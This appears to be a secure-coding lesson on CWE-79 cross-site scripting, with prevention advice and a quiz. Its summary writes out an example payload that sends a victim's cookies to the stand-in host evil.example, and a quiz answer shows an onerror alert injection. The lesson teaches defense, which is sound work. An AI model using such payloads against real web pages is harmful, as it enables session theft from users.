# CWE-79
order: 1
name: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
short: Cross-site Scripting (XSS)
category: Injection
playground: xss

## Summary
The app puts user-controlled data into a page without encoding it for the spot where it lands (HTML text, an attribute, a `<script>` block, a URL). The browser can't tell your markup from the attacker's, so it runs both. Example: a search page echoes `?q=<script>new Image().src='//evil.example/?c='+document.cookie</script>`, and everyone who clicks that link sends their cookies to the attacker.

## Impact
The attacker's JavaScript runs in the victim's session: it can steal session tokens, act as the user, rewrite the page for phishing, or log keystrokes. In 2005 the Samy worm used stored XSS to spread to over a million MySpace profiles in about 20 hours. Its payload was a friend request and "samy is my hero". Real attackers are usually less sentimental.

## Prevention
- Use a templating engine that auto-escapes by default, and don't switch it off.
- Encode output for the exact context (HTML text, attribute, JS string, URL) — escaping for one context does not protect another.
- In browsers, prefer `textContent` / `setAttribute` over `innerHTML`; if you must render HTML, sanitize with a vetted library (e.g. DOMPurify).
- Add a strict Content-Security-Policy and `HttpOnly` cookies as defense in depth.

## Quiz
Q: Which is the most reliable primary defense against XSS?
- [ ] Blocking the word "script" in user input
- [x] Context-aware output encoding (ideally automatic via the template engine)
- [ ] Using HTTPS everywhere
- [ ] Validating input in the browser before the form is submitted
> Blocklists lose: `<img src=x onerror=alert(1)>` never says "script". HTTPS protects data in transit, not what the page does with it, and attackers skip client-side checks by sending requests directly. Encoding at output time, for the right context, neutralizes the data no matter where it came from.

Q: Data was HTML-escaped and then inserted inside a `<script>` block as a JS string. Is it safe?
- [ ] Yes, HTML escaping covers every context
- [x] No — JavaScript string context needs JavaScript encoding
- [ ] Yes, as long as the page uses a CSP
> Each context has its own special characters. Inside `<script>` the JavaScript parser is in charge: HTML entities aren't decoded, and an HTML escaper leaves backslashes and line breaks alone, though they can break out of a JS string. A CSP is a safety net, not a fix.
